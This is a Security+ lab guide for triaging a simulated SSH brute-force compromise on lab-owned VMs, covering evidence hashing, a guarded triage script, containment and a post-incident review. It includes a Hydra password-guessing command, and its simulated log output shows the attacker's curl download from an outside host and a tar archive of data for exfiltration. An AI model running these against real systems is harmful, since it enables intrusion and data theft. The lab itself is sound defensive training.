# Lab 04-06 — Automated Triage of a First Incident

| Item | Value |
|---|---|
| Lab ID | `secplus-lab-04-06-automated-triage-first-incident` |
| Track / Module | Security — CompTIA Security+ — [04 Security Operations](../../README.md) |
| Level | 1 Fundamentals |
| Difficulty | Beginner |
| Estimated time | 180 minutes |
| Platforms | VirtualBox, Hyper-V, VMware Workstation |
| Requirements | Ubuntu Server 24.04 and Ubuntu Desktop 24.04 VMs, Python 3, jq, a hypervisor with snapshots — all free; Hydra optional on a lab-owned attacker VM |
| Exam mapping | CompTIA Security+ SY0-801 — 4.6.a, 4.6.b, 4.6.c, 4.6.d, 4.6.f, 4.7.a–h, 4.8.a–f |
| Validation status | Static review of the VM procedure. `make_logs.py`, `triage.py`, `evidence_collect.py` and the `grep`/`awk`/`jq` parsing commands were executed against the generated evidence while writing the lab; that output is real (the evidence files are deterministic, so your hashes match). Snapshot, memory-acquisition and nftables output is representative |

> **Legal and ethics note.** The optional live brute force (Hydra) runs only from your attacker VM against your own
> SRV-APP01 with a deliberately weak test account. Never point password-guessing tools at systems you do not own.

## 1. Objective

- Build an **automation workflow** that parses logs, detects an anomaly, enriches it through **integrations**, opens a
  ticket and proposes containment (4.6.a, 4.6.f).
- Apply **guardrails** (dry run, protected accounts, action limits, approval) and discuss automation risks, AI help and
  intended outcomes (4.6.b, 4.6.c, 4.6.d).
- Run the incident through **preparation, identification, investigation, containment, negotiation (discussion),
  eradication/recovery, notification and post-incident** (4.7.a–h).
- Use the right **log and trace types** and **data sources**, preserve **file/log integrity** with hashes and a chain
  of custody, capture a **system image** (snapshot + memory), involve **stakeholders** and practise **log parsing**
  (4.8.a–f).

## 2. Scenario

At 02:12 on a Tuesday, SRV-APP01 (sales application) logged a successful SSH password login for the `backup` account
from an Internet address after one minute of failures. Nobody is awake in IT. Corp has just written its first incident
response plan and a tiny "SOAR" script that the on-call analyst can run. You are the analyst the next morning.

## 3. Required Devices

| Device | Role | Image | vCPU / RAM | Free option |
|---|---|---|---|---|
| SRV-APP01 | Victim server | Ubuntu Server 24.04 | 1 / 2 GB | Yes |
| ANALYST01 | Analyst VM (playbook, evidence) | Ubuntu Desktop 24.04 | 2 / 4 GB | Yes |
| FW01 | Firewall, flow export, blocking | Ubuntu Server 24.04 (nftables) | 1 / 1 GB | Yes |
| ATTACK01 | Optional lab attacker 198.51.100.66 | Ubuntu Desktop 24.04 + Hydra | 1 / 2 GB | Yes |

## 4. Topology

```mermaid
flowchart LR
    ATT["ATTACK01 198.51.100.66<br/>(optional)"] --- INET(("INET 198.51.100.0/24"))
    INET --- FW01["FW01<br/>wan 198.51.100.1 · ens5 10.0.110.1<br/>flow export"]
    FW01 --- SW(("SERVERS 10.0.110.0/24"))
    SW --- APP["SRV-APP01 10.0.110.40<br/>sshd · auditd"]
    SW --- AN["ANALYST01 10.0.110.90<br/>triage.py · evidence"]
    FW01 -. "port forward 22 → SRV-APP01 (the mistake)" .-> APP
```

## 5. IP Addressing Table

| Device | Interface | IPv4 | Gateway |
|---|---|---|---|
| FW01 | wan / ens5 | 198.51.100.1/24 / 10.0.110.1/24 | — |
| SRV-APP01 | ens3 | 10.0.110.40/24 | 10.0.110.1 |
| ANALYST01 | ens3 | 10.0.110.90/24 | 10.0.110.1 |
| ATTACK01 | ens3 | 198.51.100.66/24 | 198.51.100.1 |

## 6. VLAN Table

| VLAN | Name | Subnet | Gateway | Members |
|---|---|---|---|---|
| 110 | SERVERS | 10.0.110.0/24 | 10.0.110.1 | SRV-APP01, ANALYST01 |
| — | Simulated Internet | 198.51.100.0/24 | — | FW01 wan, ATTACK01 |

## 7. Configuration Files

| File | Where | Purpose |
|---|---|---|
| [scripts/make_logs.py](scripts/make_logs.py) | ANALYST01 | Writes the synthetic evidence: `auth.log`, `flows.jsonl`, `badge.csv` |
| [scripts/triage.py](scripts/triage.py) | ANALYST01 | Playbook: parse → detect → enrich → ticket → guarded actions |
| [configs/final/guardrails.json](configs/final/guardrails.json) | ANALYST01 | Dry run, protected accounts/hosts, limits, approvals, thresholds |
| [scripts/evidence_collect.py](scripts/evidence_collect.py) | ANALYST01 | SHA-256 manifest, chain-of-custody CSV, verification |

## 8. Implementation Steps

**Task 1 — Preparation (4.7.a)**

1. Write a one-page playbook "Unauthorized SSH access": triggers, severity rules, who decides on containment, contact
   list (on-call, IT manager, legal, HR, communications), evidence to collect, out-of-band channel (phone bridge, not
   the possibly compromised mail).
2. Assign roles for the exercise: incident manager, technical lead, scribe, communications. Run a 15-minute
   **tabletop**: "the playbook disables the account of the CEO's assistant by mistake — who notices, who reverses it?"

**Task 2 — Generate or capture the evidence (4.8.a, 4.8.b)**

1. Synthetic path (recommended first): `python3 scripts/make_logs.py ~/case/evidence`.
2. Live path (optional): on SRV-APP01 create `backup` with a weak lab password, enable `PasswordAuthentication yes`,
   forward TCP 22 on FW01, then from ATTACK01 `hydra -L users.txt -P small-list.txt -t 4 ssh://198.51.100.1`. Copy
   `/var/log/auth.log` and FW01's flow export to ANALYST01.
3. Name the log and trace type of each file: `auth.log` = authentication + server log; `flows.jsonl` = network
   (NetFlow/IPFIX data source); `badge.csv` = physical access log; `sudo` lines = audit/accounting.

**Task 3 — Preserve before you analyse (4.7.c, 4.8.c)**

1. `python3 scripts/evidence_collect.py collect ~/case/evidence --case INC-20261229-198-51-100-66 --by "<your name>"`.
2. Copy the folder read-only to a second location (`chmod -R a-w`), and work only on a copy.
3. Explain each column of `custody.csv` and why every later hand-over gets a new line.

**Task 4 — Automated triage (4.6.a, 4.6.b, 4.6.f, 4.7.b)**

1. Read `guardrails.json`, then run
   `python3 scripts/triage.py --evidence ~/case/evidence --guardrails configs/final/guardrails.json --tickets ~/case/tickets`.
2. Run it a second time: the same ticket is **updated**, not duplicated (idempotence — automation logic).
3. Change `"backup"` into the `protected_accounts` list and re-run: the account action is skipped and escalated.
4. Discuss: which use cases did the script cover (anomaly detection, ticket management)? Which integrations would a
   real workflow add (SIEM query API, firewall API to block, directory API to disable, chat notification)?

**Task 5 — Investigate with log parsing (4.8.f, 4.7.c)**

```bash
cd ~/case/evidence-copy
grep -E 'Failed password' auth.log | grep -oE 'from [0-9.]+' | sort | uniq -c | sort -rn
grep -oE 'for (invalid user )?[a-z]+ from 198' auth.log | awk '{print $(NF-2)}' | sort | uniq -c | sort -rn | head -3
grep -E 'Accepted|sudo' auth.log
jq -r 'select(.dst|startswith("203.0.113.")) | [.ts,.src,.dst,.bytes_out] | @tsv' flows.jsonl
```

Build a timeline (UTC): first failure, compromise, `sudo tar` of `/srv/app/data`, tool download, outbound transfers.
The badge log shows nobody entered the server room — this was remote.

**Task 6 — System image (4.8.d)**

1. Before changing anything on SRV-APP01, take a hypervisor **snapshot including memory** (VirtualBox: *Take
   Snapshot* while running; Hyper-V: checkpoint; VMware: *Snapshot the virtual machine's memory*).
2. Capture memory from inside the guest with AVML (`sudo ./avml /mnt/usb/srv-app01.lime`) and hash it.
3. Explain the difference between this snapshot, a memory dump and a bit-level copy (`dd`/`dc3dd` of the disk taken
   later from the powered-off VM's virtual disk).

**Task 7 — Contain, eradicate, recover (4.7.d, 4.7.f)**

1. Approve the actions in the ticket: on FW01 remove the port forward and
   `sudo nft add rule inet fw forward ip saddr 198.51.100.66 drop`; on SRV-APP01 `sudo usermod -L -e 1 backup`,
   `sudo pkill -KILL -u backup`; isolate the server to a quarantine VLAN if data transfer continues.
2. Eradicate: remove `/tmp/.u` and `/tmp/.x.tgz` (after imaging), check persistence (`crontab -l -u backup`,
   `~backup/.ssh/authorized_keys`, `systemctl list-timers`, new users), rotate every credential on the host.
3. Recover: rebuild from a known-good image or restore from backup, set `PasswordAuthentication no`, allow SSH only from
   MGMT, monitor closely for 14 days.

**Task 8 — Negotiation, notification and stakeholders (4.7.e, 4.7.g, 4.8.e)**

1. Variation: an e-mail arrives demanding payment or the stolen data will be published. Write who decides (executives
   with legal counsel and the insurer), what must be verified, and why the technical team keeps recovering in parallel.
2. Notification: `/srv/app/data` holds customer records — legal decides on regulator and customer notification and
   deadlines; executives and the system owner are informed; law enforcement is an option for the extortion.
3. Stakeholders: HR (the `backup` account had no owner — accountability), accounts/finance (insurance claim, cost),
   legal (privilege, notification, evidence handling).

**Task 9 — Post-incident and outcomes (4.7.h, 4.6.c, 4.6.d)**

1. Write a short PIR: summary, timeline, impact, **root causes** (password login exposed to the Internet; a shared,
   ownerless account with a weak password; no alert at night), actions with owners and dates.
2. Measure outcomes: time from compromise (02:12) to ticket creation with and without the script — efficiency,
   reduced downtime, increased proactivity.
3. AI discussion: a chatbot could draft the PIR and the query above, an agent could execute the containment — which
   guardrails and reviews would you require before trusting either?

## 9. Verification

| # | Success criterion | Evidence |
|---|---|---|
| 1 | Playbook page and roles written; tabletop finding recorded | Document |
| 2 | Manifest and custody entry created before any analysis; verification passes on the original folder | `evidence_collect.py` output |
| 3 | Ticket shows 60 failures, user `backup`, two sudo commands, ~205 MB outbound, actions waiting for approval | Ticket JSON |
| 4 | Second run updates the same ticket (`updates: 2`) | Ticket JSON |
| 5 | Timeline with five events in UTC | Notes |
| 6 | Snapshot with memory and a hashed memory image exist | Hypervisor, `sha256sum` |
| 7 | SSH from 198.51.100.66 blocked, `backup` locked, password login disabled | `nft list ruleset`, `passwd -S backup`, `sshd -T` |
| 8 | PIR with root causes and owners | Document |

## 10. Expected Output

Real output while writing the lab:

```text
$ python3 scripts/make_logs.py evidence
wrote 70 auth lines, 13 flows, 1 badge record to evidence/

$ python3 scripts/evidence_collect.py collect evidence --case INC-20261229-198-51-100-66 --by "analyst1"
c21d9a6dad940df5407611fecffc92d16e201ec030c91ba39279c2d517750b3d  auth.log
14b9c014b67f8c24467eb56986dc6326351d877b4e02f661784d33720c4ffc82  badge.csv
e71138b517b07c979c8b5320e7ad372ad124c919467a7cb07749238d3abbcaaa  flows.jsonl
custody entries appended for case INC-20261229-198-51-100-66

$ python3 scripts/triage.py --evidence evidence --guardrails configs/final/guardrails.json --tickets tickets
INC-20261229-198-51-100-66 [critical] SSH brute force then successful login as 'backup' on srv-app01 from 198.51.100.66
  60 failures in 5 min, users tried: admin, backup, oracle, postgres, root, test, ubuntu
  post-login sudo: /usr/bin/tar czf /tmp/.x.tgz /srv/app/data
  post-login sudo: /usr/bin/curl -s -o /tmp/.u http://203.0.113.80/u
  bytes to external 203.0.113.0/24 after login: 205,010,000
  action block_ip         198.51.100.66   DRY-RUN (would execute)
  action disable_account  backup          WAITING FOR APPROVAL
  action isolate_host     10.0.110.40     WAITING FOR APPROVAL
  ticket written: tickets/INC-20261229-198-51-100-66.json (update #1)
$ python3 scripts/triage.py ... | tail -1        # second run
  ticket written: tickets/INC-20261229-198-51-100-66.json (update #2)

$ grep -E 'Failed password' auth.log | grep -oE 'from [0-9.]+' | sort | uniq -c | sort -rn
     60 from 198.51.100.66
$ grep -oE 'for (invalid user )?[a-z]+ from 198' auth.log | awk '{print $(NF-2)}' | sort | uniq -c | sort -rn | head -3
      9 test
      9 root
      9 oracle
$ jq -r 'select(.dst|startswith("203.0.113.")) | [.ts,.src,.dst,.bytes_out] | @tsv' flows.jsonl | head -2
2026-12-29T02:14:19Z	10.0.110.40	203.0.113.80	41000000
2026-12-29T02:15:19Z	10.0.110.40	203.0.113.80	41001000

$ echo "# note" >> evidence/auth.log; python3 scripts/evidence_collect.py verify evidence
auth.log: FAILED - evidence changed
badge.csv: OK
flows.jsonl: OK
```

The last command shows why you never edit original evidence: one appended line breaks the hash.

## 11. Troubleshooting Scenarios

| # | Fault to inject | Symptom |
|---|---|---|
| T1 | Set `"dry_run": false` and empty `require_approval_for` | The playbook would disable accounts and isolate the server with no human check |
| T2 | Set `"brute_force_threshold": 100` | No ticket at all although the server was compromised (false negative) |
| T3 | Analyse directly in the original evidence folder with an editor | `verify` fails; the evidence's integrity can no longer be shown |
| T4 | Reboot SRV-APP01 "to be safe" before imaging | Memory evidence (processes, network connections, the attacker's shell) is gone |
| T5 | Set `max_accounts_per_run` to 0 by mistake | Every action reports "max actions per run reached" |

<details><summary>Answer key</summary>

| # | Diagnosis | Root cause | Fix / lesson |
|---|---|---|---|
| T1 | Read `guardrails.json`; compare with the playbook's approval rule | Guardrails removed | Destructive actions need approval and a dry run first; change the automation through change control |
| T2 | Count failures with `grep -c 'Failed password'` | Threshold tuned without testing against attack data | Test tuned rules against known-bad data; measure false negatives, not only noise |
| T3 | `evidence_collect.py verify` | Original modified | Work on copies; store originals read-only; record every hand-over |
| T4 | Snapshot list empty; uptime reset | Order of volatility ignored | Snapshot/memory first, then contain |
| T5 | Output text, config review | Wrong limit value | Validate configuration (schema) and alert when automation does nothing on a confirmed detection |

</details>

## 12. Final Solution

The playbook turns 70 log lines into one critical ticket in seconds: 60 failures from 198.51.100.66, a password login as
`backup`, `sudo tar` of application data, a tool download and ~205 MB sent to 203.0.113.80. Blocking the IP runs in dry
run; disabling the account and isolating the host wait for approval. Evidence is hashed and in a custody log before
analysis; a memory snapshot and image exist. Containment blocks the source and locks the account; eradication removes
artefacts and rotates credentials; recovery rebuilds with key-only SSH from MGMT. Legal leads notification; the PIR
names three root causes with owners. Files: [scripts](scripts), [configs/final](configs/final).

## 13. Lessons Learned

- Automation is fast at the boring parts (parse, enrich, ticket); humans approve the impactful parts.
- Idempotent playbooks update cases instead of flooding the queue.
- Preserve first, analyse copies, record custody; the order of volatility decides what to capture before containment.
- Logs from different domains (authentication, network flows, physical access) answer different questions — combine them.
- The root cause is rarely "the attacker"; it is the exposure and the missing control that let them in.

## 14. Cleanup and Reset

1. SRV-APP01: delete the `backup` test account, restore `PasswordAuthentication no`, revert to the clean checkpoint, and
   delete the lab snapshots.
2. FW01: remove the port forward and the lab drop rule (`sudo nft -a list chain inet fw forward`, `sudo nft delete rule ... handle <n>`).
3. ANALYST01: securely delete `~/case` when the exercise report is done (`rm -rf ~/case`), and the memory image.
4. ATTACK01: delete the word lists; power it off.
